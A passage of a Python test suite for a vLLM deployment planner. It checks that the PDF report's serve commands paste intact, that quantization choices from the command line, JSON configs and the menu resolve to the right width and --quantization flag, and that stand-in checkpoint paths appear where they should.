                assert "no FP8 weight kernel" in str(refused), (raw, str(refused))
            else:
                raise AssertionError(f"{raw}: FP8 weights planned on an MI210")

test("a GGUF plan at one byte per parameter is not refused as FP8; FP8 by width or by name still is",
     check_a_gguf_plan_at_one_byte_per_parameter_is_not_refused_as_fp8)


print("\nA command copied out of the PDF pastes as the same command")


def shell_words(text):
    """The commands a shell reads from pasted text, each as its words: a backslash-newline
    outside single quotes removed, as bash removes it even inside a word; any other newline
    outside quotes ending a command, which shlex alone would read as a space; then quotes,
    escapes and comments read the way a shell reads them. Comment-only lines read as none."""
    commands, out, quote, i = [], "", "", 0
    while i < len(text):
        ch = text[i]
        if ch == "\\" and quote != "'" and i + 1 < len(text):
            out += "" if text[i + 1] == "\n" else text[i:i + 2]
            i += 2
            continue
        if ch == "\n" and not quote:
            commands, out = commands + [out], ""
            i += 1
            continue
        if ch in "'\"" and quote in ("", ch):
            quote = "" if quote else ch
        out += ch
        i += 1
    return [words for words in (shlex.split(c, comments=True) for c in commands + [out]) if words]


def check_a_command_copied_out_of_the_pdf_pastes_as_the_same_command():
    """Every command the PDF can print, each line laid out by reportlab at the width of the
    PDF's own frame: no line wraps, and the lines as the PDF prints them (reportlab's own
    text, runs of spaces as one) paste as the command's own words. A wrapped `\\` used to
    land on a line of its own, ending the ROCm command before its image, and a wrapped
    comment ran its tail as a command. Swept over every preset at every --prec on every
    card, the FP8 refusal, a plan that does not fit, and model paths a user gives: a long
    absolute path, a long hub id, and one with a run of spaces, a quote and an &, each on
    both vendors at three precisions."""
    parser = gr.build_parser()
    small = gr.arch_fields(gr.PRESETS["llama31-8b"])
    obj = gr.ReportCard(gr.from_cli_args(parser.parse_args(["--preset", "llama31-8b"])), output_path=os.devnull)
    # The frame's text width, from reportlab's own document and frame, not from the report.
    from reportlab.platypus import SimpleDocTemplate
    from reportlab.platypus.frames import Frame
    doc = SimpleDocTemplate(io.BytesIO(), pagesize=gr.A4, leftMargin=obj.margin, rightMargin=obj.margin)
    width = Frame(doc.leftMargin, doc.bottomMargin, doc.width, doc.height)._aW
    cmds = set()
    for key in gr.PRESETS:
        for prec in gr.PRECISIONS:
            for slug in gr.GPUS:
                args = ["--preset", key, "--gpu", slug, "--prec", "bf16" if prec == "fp8" and slug in FP8_GATED else prec]
                cfg = dict(gr.from_cli_args(parser.parse_args(args)), **small)
                if prec == "fp8" and slug in FP8_GATED:
                    cfg.update(bpp=1, quant="fp8")
                cmds.add(gr.build_vllm_cmd(cfg, gr.compute(cfg)))
                cmds.add(gr.build_vllm_cmd(cfg, dict(gr.compute(cfg), fits=False)))
    presets = set(cmds)
    users = ["/mnt/" + "/".join(f"team-{i}/checkpoints-v{i}.{i}" for i in range(8)) + "/model.gguf",
             "some-organisation/" + "-".join(["a-very-long-model-name"] * 6),
             "/opt/my  models/x & y'z",
             # What a Paragraph reads as markup, which escape() keeps as text.
             "/opt/models/<x>", "/opt/a>b", "/opt/a&amp;b", "/opt/a<br/>b",
             # Long enough that a break falls inside the quotes shlex.quote() puts round it.
             "/srv/team  shared/" + "/".join(f"run {i}" for i in range(16)) + "/model weights.gguf"]
    # Every length from a line that fits to one that breaks between words (the path on a
    # line of its own) to one that breaks inside the path, as an absolute path, which the
    # ROCm command also mounts, and as a hub id.
    flat = "/srv/" + "/".join(f"d{i:03d}" for i in range(60))
    users += [flat[:n] for n in range(20, 181, 4)] + ["org/" + "m" * (n - 4) for n in range(20, 181, 4)]
    with tempfile.TemporaryDirectory() as tmp:
        for model in users:
            for slug in ("h100-80", "mi300x-192", "mi250x-128"):
                for extra in ({}, {"quant": "awq"}, {"quant": "gguf", "bpp": 0.63}):
                    if model.startswith(("org/", flat[:20])) and extra:
                        continue
                    config = os.path.join(tmp, "c.json")
                    with open(config, "w") as fh:
                        json.dump(dict(small, gpu=slug, n_gpu=3, hf_model=model, **extra), fh)
                    cfg = gr.from_json(config)
                    cmds.add(gr.build_vllm_cmd(cfg, gr.compute(cfg)))
    broken, kinds = 0, {"between words": 0, "inside a word": 0, "inside quotes": 0}
    for cmd in sorted(cmds):
        paras = obj.command_paragraphs(cmd)
        for p in paras:
            p.wrap(width, 10_000)
            assert len(p.blPara.lines) == 1, f"the PDF wraps {p.text!r} at {width:.1f} pt"
        printed = [unescape(p.text) for p in paras]
        assert shell_words("\n".join(printed)) == shell_words(cmd), \
            f"copied out of the PDF, this is another command:\n{cmd}\n--- the PDF prints ---\n" + "\n".join(printed)
        broken += len(paras) > len(cmd.split("\n"))
        sizes = {p.style.fontSize for p in paras}
        assert len(sizes) == 1 and 6.5 <= min(sizes) <= max(sizes) <= 8, f"the block's font sizes {sizes}:\n{cmd}"
        if cmd in presets:
            # pdftotext -layout indents every line by a space, and a shell reads an indented
            # continuation as a new word: a preset's command must paste the same that way too.
            assert not [l for l in printed if not l.startswith("#") and l.endswith("\\") and not l.endswith(" \\")], \
                f"a preset's command is broken inside a word:\n" + "\n".join(printed)
            assert shell_words("\n".join(" " + l for l in printed)) == shell_words(cmd), \
                "an indented copy of a preset's command is another command:\n" + "\n".join(printed)
        ends = [line for line in printed if not line.startswith("#")]
        kinds["between words"] += sum(l.endswith(" \\") for l in ends) - sum(l.endswith(" \\") for l in cmd.split("\n"))
        kinds["inside a word"] += sum(l.endswith("\\") and not l.endswith((" \\", "'\\")) for l in ends)
        kinds["inside quotes"] += sum(l.endswith("'\\") for l in ends)
    assert len(cmds) >= 300 and broken >= 40, f"{len(cmds)} commands, {broken} of them broken: the sweep reached too few"
    assert all(n >= 10 for n in kinds.values()), f"the sweep broke too few lines of some kind: {kinds}"

test("a command copied out of the PDF pastes as the same command, for every preset, precision, card and a user's long or odd path",
     check_a_command_copied_out_of_the_pdf_pastes_as_the_same_command)


print("\nA preset's own repo is no pre-quantized checkpoint")

# The stand-in path a command names on a preset's own repo for AWQ, GPTQ and every GGUF
# level, and the line saying what goes there: a contract, so literals here with the repo
# filled in, never read back from generate_report.py. tests/model.test.js holds the page
# to the same literals, so the two engines print the same thing.
STAND_IN_FORMS = {"awq": "the Hugging Face id of the AWQ checkpoint, or its absolute path on the GPU server",
                  "gptq": "the Hugging Face id of the GPTQ checkpoint, or its absolute path on the GPU server",
                  "gguf": "the GGUF checkpoint as repo_id:quant_type, or the absolute path of its .gguf file"}


def stand_in_for(quant, repo):
    if quant not in STAND_IN_FORMS:
        return None
    name = repo.split("/")[-1]
    path = f"/opt/models/{name}.gguf" if quant == "gguf" else f"/opt/models/{name}-{quant.upper()}"
    return path, f"# {quant.upper()} needs a pre-quantized checkpoint, which {repo} is not: replace {path} with {STAND_IN_FORMS[quant]}."


def pdf_prints(strings, cmd):
    """Whether the PDF's strings carry every line of the command: a comment the PDF breaks
    into several (pdf_command_lines()) read back as one."""
    strings = [s.strip() for s in strings]
    comments = " ".join(s[1:].strip() for s in strings if s.startswith("#"))
    return all(" ".join(line.split()[1:]) in comments if line.startswith("#") else line.strip() in strings
               for line in cmd.split("\n"))


def assert_command_names(cmd, repo, quant, vendor, replaced, where):
    """The rule, on one printed command: a stand-in and its line exactly when `replaced`,
    the base repo as --tokenizer exactly for GGUF then, and the repo itself otherwise."""
    lines = cmd.split("\n")
    want = stand_in_for(quant, repo) if replaced else None
    model = want[0] if want else repo
    assert (lines[0] == want[1]) if want else not any("pre-quantized" in l for l in lines), \
        f"{where}: the stand-in's line is {'missing' if want else 'there'}:\n{cmd}"
    if want:
        # The PDF wraps the line, so a command copied out of it pastes the wrapped part as
        # shell input: nothing past the # may be a character a shell reads as special.
        assert not re.search(r"['\"`$;&|<>(){}\\*?!#~]", lines[0][1:]), f"{where}: a shell-special character in {lines[0]!r}"
        assert model.startswith("/") and not re.search(r"[\s<>]", model) and not gr.unresolvable_model_path(model), \
            f"{where}: the stand-in {model} is not an absolute path free of spaces and <>"
    assert (f"    {model} \\" if vendor == "amd" else f"vllm serve {model} \\") in lines, \
        f"{where}: the command does not name {model}:\n{cmd}"
    assert (f"    --tokenizer {repo} \\" in lines) == bool(want and quant == "gguf"), \
        f"{where}: --tokenizer {'missing from' if want and quant == 'gguf' else 'on'} the command:\n{cmd}"
    return lines


def check_every_preset_at_every_precision_names_a_stand_in_exactly_for_awq_gptq_and_gguf():
    """from_cli_args() for every preset at every --prec on every catalog row, the
    architecture shrunk to 8B so every plan fits and prints a command: AWQ, GPTQ and each
    GGUF level name the stand-in under its line, GGUF with the base repo as --tokenizer,
    and BF16 and FP8 the preset's repo. Then the PDF prints every line of it, on both
    vendors, at every precision."""
    parser = gr.build_parser()
    small = gr.arch_fields(gr.PRESETS["llama31-8b"])
    named = 0
    for key, preset in gr.PRESETS.items():
        for prec in gr.PRECISIONS:
            for slug, card in gr.GPUS.items():
                if prec == "fp8" and slug in FP8_GATED:
                    continue
                cfg = gr.from_cli_args(parser.parse_args(["--preset", key, "--gpu", slug, "--prec", prec]))
                cfg.update(small)
                comp = gr.compute(cfg)
                if not comp["fits"]:
                    continue
                quant = cfg["quant"]
                assert_command_names(gr.build_vllm_cmd(cfg, comp), preset["hf"], quant, card["vendor"],
                                     quant in ("awq", "gptq", "gguf"), f"{key} --prec {prec} on {slug}")
                named += quant in ("awq", "gptq", "gguf")
    assert named >= len(gr.PRESETS) * 5 * 10, f"only {named} plans named a stand-in"
    for slug in ("h100-80", "mi300x-192"):
        for prec in gr.PRECISIONS:
            cfg = gr.from_cli_args(parser.parse_args(["--preset", "llama31-8b", "--gpu", slug, "--prec", prec]))
            cmd = gr.build_vllm_cmd(cfg, gr.compute(cfg))
            assert pdf_prints(story_strings(cfg), cmd), f"--prec {prec} on {slug}: the PDF does not print the command"

test("every preset at every --prec on every card: a stand-in path and its line exactly for AWQ, GPTQ and GGUF, in the command and the PDF",
     check_every_preset_at_every_precision_names_a_stand_in_exactly_for_awq_gptq_and_gguf)


def check_a_model_path_the_user_gave_is_never_replaced():
    """A JSON config's hf_model, even one naming the preset's own repo, a JSON config with
    no preset that claims to carry one, and the menu's own model id: never replaced. A
    preset's repo is, on the JSON and menu paths too."""
    path = "/srv/models/llama-8b-awq"
    cases = [({"preset": "llama31-8b", "hf_model": path}, path, False),
             ({"preset": "llama31-8b", "hf_model": "meta-llama/Llama-3.1-8B-Instruct"},
              "meta-llama/Llama-3.1-8B-Instruct", False),
             ({"params": 8, "layers": 32, "kv_heads": 8, "hf_model": path, "model_from_preset": True}, path, False),
             ({"preset": "llama31-8b"}, "meta-llama/Llama-3.1-8B-Instruct", True)]
    with tempfile.TemporaryDirectory() as tmp:
        for raw, repo, replaced in cases:
            for quant, bpp in (("awq", None), ("gptq", None), ("gguf", 0.63)):
                for slug in ("h100-80", "mi300x-192"):
                    config = os.path.join(tmp, "c.json")
                    with open(config, "w") as fh:
                        json.dump(dict(raw, gpu=slug, quant=quant, **({"bpp": bpp} if bpp else {})), fh)
                    cfg = gr.from_json(config)
                    cmd = gr.build_vllm_cmd(cfg, gr.compute(cfg))
                    assert_command_names(cmd, repo, quant, gr.GPUS[slug]["vendor"], replaced,
                                         f"JSON {sorted(raw)} --quantization {quant} on {slug}")
                    assert pdf_prints(story_strings(cfg), cmd), \
                        f"JSON {sorted(raw)} --quantization {quant}: the PDF does not print the command"
    # The menu: a model id typed for a custom architecture, then a preset, each at AWQ and Q4_K_M.
    h100 = str(list(gr.GPUS).index("h100-80") + 1)
    for choice, typed in (("custom", path), ("custom", "meta-llama/Llama-3.1-8B-Instruct"),
                          (str(list(gr.PRESETS).index("llama31-8b") + 1), None)):
        for menu_pick, quant in (("3", "awq"), ("4", "gguf")):
            answers = ([choice] + (["8", "100", "32", "8", "128", "0", typed, "mine"] if typed else [])
                       + [h100, "1", menu_pick, "n", "8192", "1"])
            with unittest.mock.patch("builtins.input", side_effect=answers), contextlib.redirect_stdout(io.StringIO()):
                cfg = gr.interactive_mode()
            assert cfg["quant"] == quant, (choice, menu_pick, cfg["quant"])
            assert_command_names(gr.build_vllm_cmd(cfg, gr.compute(cfg)), typed or "meta-llama/Llama-3.1-8B-Instruct",
                                 quant, "nvidia", typed is None, f"the menu's {choice} at {quant}")

test("a model path the user gave is never replaced, on the JSON and menu paths; a preset's own repo is",
     check_a_model_path_the_user_gave_is_never_replaced)


# What each interactive menu choice is, as the contract: its bytes per parameter and
# the --quantization it means.
MENU_QUANT = {"BF16": (2.0, ""), "FP8": (1.0, "fp8"), "INT4/AWQ": (0.5, "awq"),
              "Q4_K_M": (0.63, "gguf"), "Q6_K": (0.82, "gguf")}


def check_every_interactive_choice_names_its_quantization_in_the_command():
    """interactive_mode() never set quant, so the PDF's command carried no
    --quantization for any choice. For FP8 that loaded BF16 weights, twice the
    memory the report had sized. Every choice the menu prints, on a card that runs
    all of them: the choice is the one asked for, and the command names it."""
    for n, label in enumerate(MENU_QUANT, 1):
        answers = [str(list(gr.PRESETS).index("llama31-8b") + 1), str(list(gr.GPUS).index("h100-80") + 1), "1",
                   str(n), "n", "8192", "1"]
        out = io.StringIO()
        with unittest.mock.patch("builtins.input", side_effect=answers), contextlib.redirect_stdout(out):
            cfg = gr.interactive_mode()
        assert f"  {n}. {label} (" in out.getvalue(), f"menu choice {n} is not {label}: {out.getvalue()[-400:]}"
        bpp, quant = MENU_QUANT[label]
        assert (cfg["bpp"], cfg["quant"]) == (bpp, quant), f"{label}: cfg says {cfg['bpp']}, {cfg['quant']!r}"
        c = gr.compute(cfg)
        cmd = gr.build_vllm_cmd(cfg, c)
        assert c["fits"], f"{label}: 8B should fit one H100, or this checks nothing"
        assert ((f"    --quantization {quant} \\" in cmd.split("\n")) if quant else "--quantization" not in cmd), (
            f"{label}: the command does not say --quantization {quant or '(none)'}: {cmd}")

test("every interactive precision choice names its quantization in the PDF's command",
     check_every_interactive_choice_names_its_quantization_in_the_command)


def check_a_one_byte_json_config_is_fp8_in_the_command():
    """from_json() accepted {"bpp": 1} with no quant, and compute() sized it as FP8
    while the command named no quantization, so it loaded BF16. One byte per
    parameter is FP8, by compute()'s own test, so the command now says so. A width
    that isn't unambiguous (0.5 is AWQ, GPTQ or a GGUF level) is refused without a
    quantization, and an explicit quant is never overridden. Both of from_json()'s
    branches, a preset's and a config's own fields: the fill once moved into the
    preset branch alone and every test passed. A quantization in another case is
    written in vLLM's."""
    for base in ({"preset": "llama31-8b"}, gr.arch_fields(gr.PRESETS["llama31-8b"])):
        def plan(raw):
            with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as f:
                json.dump(dict(base, gpu="h100-80", **raw), f)
            try:
                cfg = gr.from_json(f.name)
            finally:
                os.unlink(f.name)
            return cfg, gr.build_vllm_cmd(cfg, gr.compute(cfg))
        branch = "preset" if "preset" in base else "own fields"
        cfg, cmd = plan({"bpp": 1})
        assert cfg["quant"] == "fp8" and "    --quantization fp8 \\" in cmd.split("\n"), (branch, cfg.get("quant"), cmd)
        try:
            plan({"bpp": 0.5})
        except gr.PlanRefused:
            pass
        else:
            raise AssertionError(f"{branch}: bpp 0.5 with no quantization was planned")
        cfg, cmd = plan({"bpp": 1, "quant": "fp8"})
        assert cfg["quant"] == "fp8", (branch, cfg.get("quant"))
        cfg, cmd = plan({"bpp": 0.5, "quant": "gptq"})
        assert cfg["quant"] == "gptq" and "    --quantization gptq \\" in cmd.split("\n"), (branch, cfg.get("quant"), cmd)
        cfg, cmd = plan({"bpp": 0.5, "quant": "AWQ"})
        assert cfg["quant"] == "awq" and "    --quantization awq \\" in cmd.split("\n"), (branch, cfg.get("quant"), cmd)
        # An empty quantization is no quantization: the fill applies to it as it does
        # to a missing one. Once it checked for the key alone and every test passed.
        cfg, cmd = plan({"bpp": 1, "quant": ""})
        assert cfg["quant"] == "fp8" and "    --quantization fp8 \\" in cmd.split("\n"), (branch, cfg.get("quant"), cmd)
        cfg, cmd = plan({"bpp": 0.5, "quant": " gptq "})
        assert cfg["quant"] == "gptq" and "    --quantization gptq \\" in cmd.split("\n"), (branch, cfg.get("quant"), cmd)

test("a JSON config at one byte per parameter is FP8 in the command; a width without a method is refused",
     check_a_one_byte_json_config_is_fp8_in_the_command)


# A JSON config's precision, as the owner decided it (2026-09-27, decision desk A1, A2,
# A3): only a quantization vLLM v0.30.0 serves on the card's vendor; the width comes
# from the method where the method fixes it (one width in --prec's table, or any of
# vLLM's FP8 methods, at one byte); the plan never guesses; and a config naming neither a
# precision nor a preset is the BF16 checkpoint its command loads. One that names a preset
# and no precision takes the card's default, as --preset does (the owner's decision,
# 2026-12-25). The lists, the FP8 methods and the refusals' words are the contract.
VLLM_QUANTIZATIONS_CONTRACT = {
    "nvidia": ("awq", "auto_awq", "fp8", "fbgemm_fp8", "fp_quant", "modelopt", "modelopt_fp4", "modelopt_mxfp8",
               "modelopt_mixed", "auto_gptq", "gptq", "gptq_marlin", "awq_marlin", "humming", "compressed-tensors",
               "experts_int8", "quark", "moe_wna16", "torchao", "inc", "mxfp4", "gpt_oss_mxfp4", "deepseek_v4_fp8",
               "online", "fp8_per_tensor", "fp8_per_block", "fp8_per_channel", "int8_per_channel_weight_only",
               "nvfp4_per_token", "mxfp8", "gguf"),
    "amd": ("awq", "auto_awq", "awq_marlin", "gptq", "auto_gptq", "fp8", "deepseek_v4_fp8", "compressed-tensors",
            "fbgemm_fp8", "inc", "quark", "mxfp4", "mxfp8", "torchao", "modelopt", "modelopt_fp4", "modelopt_mxfp8",
            "modelopt_mixed", "fp8_per_tensor", "fp8_per_block", "fp8_per_channel", "online", "gpt_oss_mxfp4",
            "gguf"),
}
FP8_METHODS_CONTRACT = ("fp8", "fbgemm_fp8", "deepseek_v4_fp8", "fp8_per_tensor", "fp8_per_block", "fp8_per_channel",
                        "mxfp8", "modelopt_mxfp8")
JSON_WIDTH_GGUF = " (GGUF: Q2_K 0.35, Q4_K_M 0.63, Q5_K_M 0.71, Q6_K 0.82, Q8_0 1.1)"


def check_the_quantization_lists_are_vllm_v0_30_0s():
    """The planner's lists are the contract's: NVIDIA every built-in method of vLLM
    v0.30.0 (CUDA sets no allow-list), AMD ROCm's allow-list, both with gguf; AMD's is
    NVIDIA's less the CUDA-only ones; the FP8 methods are on both. Changing a list is
    changing a public claim, so it changes this literal too."""
    assert gr.VLLM_QUANTIZATIONS == VLLM_QUANTIZATIONS_CONTRACT, gr.VLLM_QUANTIZATIONS
    assert gr.FP8_METHODS == FP8_METHODS_CONTRACT, gr.FP8_METHODS
    assert set(gr.GPUS[s]["vendor"] for s in gr.GPUS) == set(VLLM_QUANTIZATIONS_CONTRACT)
    assert set(VLLM_QUANTIZATIONS_CONTRACT["amd"]) < set(VLLM_QUANTIZATIONS_CONTRACT["nvidia"])
    assert set(FP8_METHODS_CONTRACT) <= set(VLLM_QUANTIZATIONS_CONTRACT["amd"])

test("the planner accepts exactly vLLM v0.30.0's quantizations per vendor, and knows its FP8 methods",
     check_the_quantization_lists_are_vllm_v0_30_0s)


def json_precision(quant, bpp, vendor):
    """What a JSON config giving quant and bpp (None where absent) plans as on this
    vendor's card, (bpp, quant), or the refusal it gets, in the engine's order: the
    vendor's list, a width of 0 or less, then the width rules."""
    widths = {}
    for b, q in PRECISIONS_CONTRACT.values():
        if q:
            widths.setdefault(q, set()).add(b)
    fixed = {**{q: next(iter(ws)) for q, ws in widths.items() if len(ws) == 1},
             **{m: 1 for m in FP8_METHODS_CONTRACT}}
    q = (quant or "").strip().lower()
    served = VLLM_QUANTIZATIONS_CONTRACT[vendor]
    if q and q not in served:
        return (f'"quant": {q!r} isn\'t a quantization vLLM v0.30.0 serves on {"AMD" if vendor == "amd" else "NVIDIA"} '
                f'cards, so the printed command would stop at startup. Use one of: {", ".join(sorted(served))}.')
    if bpp is not None and bpp <= 0:
        return f'"bpp": {bpp} can\'t be a width: a weight takes more than 0 bytes per parameter.'
    if bpp is None:
        if q and q not in fixed:
            return (f'"quant": {q!r} has no single width, so the plan can\'t size the weights without "bpp", '
                    f'their bytes per parameter. Give it{JSON_WIDTH_GGUF if q == "gguf" else ""}.')
        return (fixed.get(q, 2), q)
    if q in fixed and bpp != fixed[q]:
        w = fixed[q]
        return (f'"quant": {q!r} is {w:g} byte{"" if w == 1 else "s"} per parameter, but "bpp" says {bpp}. '
                f'Drop "bpp", or make the two agree.')
    if not q and bpp not in (1, 2):
        return (f'"bpp": {bpp} names no quantization, so the printed command would load the BF16 checkpoint '
                f'at 2 bytes per parameter. Add "quant" (awq, gptq or gguf), or give "bpp": 2 for BF16.')
    return (bpp, "fp8" if bpp == 1 and not q else q)


class Absent:
    """A key a JSON config leaves out, where None is the null it writes."""
    def __repr__(self):
        return "<absent>"


ABSENT = Absent()
JSON_NAMES = sorted(set(VLLM_QUANTIZATIONS_CONTRACT["nvidia"]) | set(VLLM_QUANTIZATIONS_CONTRACT["amd"]))
# Every quantization a JSON config can give: absent, null, empty, two other spellings,
# --prec's own tokens that aren't methods, names vLLM doesn't serve, and every name on
# either of vLLM's lists. A null was never given, so one read as the name "none" passed.
JSON_METHODS = {q for _, q in PRECISIONS_CONTRACT.values() if q}
JSON_QUANTS = [ABSENT, None, "", " FP8", "Fp8_Per_Block ", "float8", "bogus",
               *sorted(t for t in PRECISIONS_CONTRACT if t not in JSON_METHODS), *JSON_NAMES]
# Model ids that name a quantization, as real ones do (-FP8, -AWQ, -GGUF, a GGUF level):
# one per name on either list and per GGUF level, and none, for the preset's own. The
# ids were the presets', so a width read off a model id that names FP8 passed.
JSON_MODEL_IDS = [None, *(f"org/model-{name}" for name in JSON_NAMES),
                  *(f"org/model-{level}" for level in re.findall(r"(Q\w+) [\d.]+", JSON_WIDTH_GGUF))]


def json_config_outcome(config, raw):
    """from_json() on this config, written to the file config: (bpp, quant), or the refusal."""
    with open(config, "w") as f:
        json.dump(raw, f)
    try:
        with contextlib.redirect_stdout(io.StringIO()):
            cfg = gr.from_json(config)
    except gr.PlanRefused as refused:
        return str(refused)
    return cfg["bpp"], cfg.get("quant") or ""


# The smallest dense preset and the smallest MoE one, so most cards fit them and print
# their command.
JSON_SIZES = {k: gr.arch_fields(p)["params"] for k, p in gr.PRESETS.items()}
JSON_MODELS = (min((k for k, p in gr.PRESETS.items() if gr.arch_fields(p).get("active", 100) >= 100), key=JSON_SIZES.get),
               min((k for k, p in gr.PRESETS.items() if gr.arch_fields(p).get("active", 100) < 100), key=JSON_SIZES.get))


def json_precision_on(quant, bpp, row, preset):
    """json_precision() on this card: FP8 weights on a card that can't run them get the
    FP8 refusal instead. A config that names a preset and no precision (no width, and a
    quantization absent, null or blank) gets the card's default: FP8, or BF16 on the
    three gated cards."""
    if preset and bpp is None and (quant is ABSENT or not (quant or "").strip()):
        return (2, "") if any(row is gr.GPUS[slug] for slug in FP8_GATED) else (1, "fp8")
    want = json_precision(None if quant is ABSENT else quant, bpp, row["vendor"])
    # FP8 by an FP8 method's name, or by one byte per parameter with no method named.
    if isinstance(want, tuple) and (want[1] in FP8_METHODS_CONTRACT or (want[0] == 1 and not want[1])) \
            and gr.fp8_weights_blocked(row):
        want = fp8_reason(row) + " Choose --prec bf16, awq or gptq."
    return want


def check_a_json_configs_precision_is_what_its_method_fixes_or_refused():
    """A JSON config without "bpp" was sized at 0.5 whatever it named, and any name went
    into --quantization. Every quantization above meets every width (none, 0, a
    negative, and each the report can label, each whole one written both as an integer
    and as a float) under every model (the smallest dense and MoE presets), KV cache and
    branch, with the cards and the model ids rotating. It is planned at the width and
    with the --quantization the owner's rules give, or refused with their words; FP8 on
    a card that can't run it gets the FP8 refusal. The sweep asserts every quantization
    met every card, every model id, and every width under every model, KV cache and
    branch. The widths were given as JSON writes them from Python, 1 and never 1.0, so
    1.0 contradicting fp8, 1.0 alone planned as BF16 and 0.0 planned all passed."""
    labelled = sorted({b for b, _ in PRECISIONS_CONTRACT.values()} | {0.35, 0.71, 0.25})
    widths = [None, *(w for b in (-1, 0, *labelled) for w in ((b, float(b)) if isinstance(b, int) else (b,)))]
    dense, moe = JSON_MODELS
    cards = list(gr.GPUS.items())
    assert len(cards) >= len(widths), "each turn must reach every width"
    planned, commanded, met = set(), set(), {}
    with tempfile.TemporaryDirectory() as d:
        config = os.path.join(d, "c.json")
        for qi, quant in enumerate(JSON_QUANTS):
            # Model, KV cache and branch step in whole turns, and the width steps with the
            # card inside each turn, so every quantization meets every width under every
            # model, KV cache and branch. A width is keyed by its repr: 1 == 1.0.
            for turn in range(8):
                model, kv, branch = (dense if turn < 4 else moe), turn % 2, (turn // 2) % 2
                for ci, (slug, row) in enumerate(cards):
                    bpp = widths[(ci + qi + 5 * turn) % len(widths)]
                    hf = JSON_MODEL_IDS[(turn * len(cards) + ci + qi) % len(JSON_MODEL_IDS)]
                    met.setdefault(quant, set()).update({("card", slug), ("id", hf), ("combo", repr(bpp), model, kv, branch)})
                    base = {"preset": model} if branch == 0 else gr.arch_fields(gr.PRESETS[model])
                    raw = dict(base, gpu=slug, n_gpu=BOARD_SAMPLE[(ci + qi) % len(BOARD_SAMPLE)])
                    if kv:
                        raw["kv_bpp"] = 1
                    if quant is not ABSENT:
                        raw["quant"] = quant
                    if bpp is not None:
                        raw["bpp"] = bpp
                    if hf:
                        raw["hf_model"] = hf
                    want = json_precision_on(quant, bpp, row, branch == 0)
                    with open(config, "w") as f:
                        json.dump(raw, f)
                    try:
                        with contextlib.redirect_stdout(io.StringIO()):
                            cfg = gr.from_json(config)
                        got = (cfg["bpp"], cfg.get("quant") or "")
                        if model == dense:
                            planned.add((quant, repr(bpp)))
                        comp = gr.compute(cfg)
                        if comp["fits"]:  # a plan that doesn't fit prints a note, not a command
                            flags = [line for line in gr.build_vllm_cmd(cfg, comp).split("\n") if "--quantization" in line]
                            assert flags == ([f"    --quantization {got[1]} \\"] if got[1] else []), (slug, raw, flags)
                            if model == dense:
                                commanded.add((quant, repr(bpp)))
                    except gr.PlanRefused as refused:
                        got = str(refused)
                    assert got == want, (slug, branch, model, kv, quant, bpp, hf, got, want)
    everything = ({("card", s) for s, _ in cards} | {("id", h) for h in JSON_MODEL_IDS}
                  | {("combo", repr(w), m, k, b) for w in widths for m in (dense, moe) for k in (0, 1) for b in (0, 1)})
    missed = {q: sorted(everything - seen, key=str)[:3] for q, seen in met.items() if everything - seen}
    assert not missed, f"quantizations that missed a value: {missed}"
    assert planned and planned == commanded, f"planned, but no card printed their command: {sorted(planned - commanded, key=str)[:8]}"

test("a JSON config's quantization is one vLLM serves on the card's vendor, sized by what its method fixes, or refused",
     check_a_json_configs_precision_is_what_its_method_fixes_or_refused)


def check_a_model_id_never_sets_the_width():
    """Where a JSON config gives no width, the rules resolve one, and real model ids
    name a quantization (-FP8, -AWQ, a GGUF level). The rules must not read them: every
    quantization above, without "bpp", under every model id above, is planned or
    refused as it is without one, with the cards, models and branches rotating. The
    sweep met the ids with a width given, mostly, so a no-width method sized at the
    width its model id suggested passed."""
    cards = list(gr.GPUS.items())
    with tempfile.TemporaryDirectory() as d:
        config = os.path.join(d, "c.json")
        for qi, quant in enumerate(JSON_QUANTS):
            for hi, hf in enumerate(JSON_MODEL_IDS):
                k = qi + hi
                slug, row = cards[k % len(cards)]
                model, branch = JSON_MODELS[k % 2], (k // 2) % 2
                raw = dict({"preset": model} if branch == 0 else gr.arch_fields(gr.PRESETS[model]), gpu=slug)
                if quant is not ABSENT:
                    raw["quant"] = quant
                if hf:
                    raw["hf_model"] = hf
                got = json_config_outcome(config, raw)
                assert got == json_precision_on(quant, None, row, branch == 0), (slug, model, branch, quant, hf, got)

test("a JSON config's model id never sets its width: without \"bpp\", every quantization is judged the same "
     "whatever quantization its model id names",
     check_a_model_id_never_sets_the_width)


def check_a_json_preset_without_a_precision_plans_what_the_cli_plans():
    """{"preset": ..., "gpu": ...} and --preset ... --gpu ... are one request. The JSON one
    planned BF16 while the command line planned FP8, so the same preset on the same card
    got two answers. Every preset on every card, with the quantization absent, null, empty
    and blank: the same precision, sizing and command as the command line's. Naming no
    preset, or one the planner doesn't have, is not naming a preset: the config's own
    fields still plan BF16. A width alone still decides: 2 is BF16 on every card. And a
    quantization of the wrong type is still an error that names its key, not a blank."""
    parser = gr.build_parser()
    own = gr.arch_fields(gr.PRESETS["llama31-8b"])

    def load(raw):
        with open(config, "w") as f:
            json.dump(raw, f)
        with contextlib.redirect_stdout(io.StringIO()):
            return gr.from_json(config)

    with tempfile.TemporaryDirectory() as d:
        config = os.path.join(d, "c.json")
        for slug in gr.GPUS:
            want = (2, "") if slug in FP8_GATED else (1, "fp8")
            for preset in gr.PRESETS:
                cli = gr.from_cli_args(parser.parse_args(["--preset", preset, "--gpu", slug]))
                comp = gr.compute(cli)
                for blank in ({}, {"quant": None}, {"quant": ""}, {"quant": "  "}):
                    cfg = load(dict({"preset": preset, "gpu": slug, "ctx": cli["ctx"], "conc": cli["conc"]}, **blank))
                    where = f"{preset} on {slug}, {blank}"
                    assert (cfg["bpp"], cfg.get("quant") or "") == want, f"{where}: {cfg['bpp']}/{cfg.get('quant')!r}"
                    got = gr.compute(cfg)
                    assert got == comp, f"{where}: sized unlike the command line's plan"
                    if comp["fits"]:
                        assert gr.build_vllm_cmd(cfg, got) == gr.build_vllm_cmd(cli, comp), f"{where}: another command"
            for raw in (own, dict(own, preset="no-such-preset"), {"preset": "llama31-8b", "bpp": 2},
                        {"preset": "llama31-8b", "bpp": 2.0, "quant": ""}):
                cfg = load(dict(raw, gpu=slug))
                assert (cfg["bpp"], cfg.get("quant") or "") == (2, ""), (slug, raw, cfg["bpp"], cfg.get("quant"))
        for bad in (False, 0, [], {}):
            try:
                cfg = load({"preset": "llama31-8b", "gpu": "h100-80", "quant": bad})
            except TypeError as e:
                assert "cfg['quant']" in str(e), (bad, str(e))
            else:
                raise AssertionError(f'"quant": {bad!r} was planned as {cfg["bpp"]}/{cfg["quant"]!r}')
    readme = open(os.path.join(ROOT, "README.md"), encoding="utf-8").read()
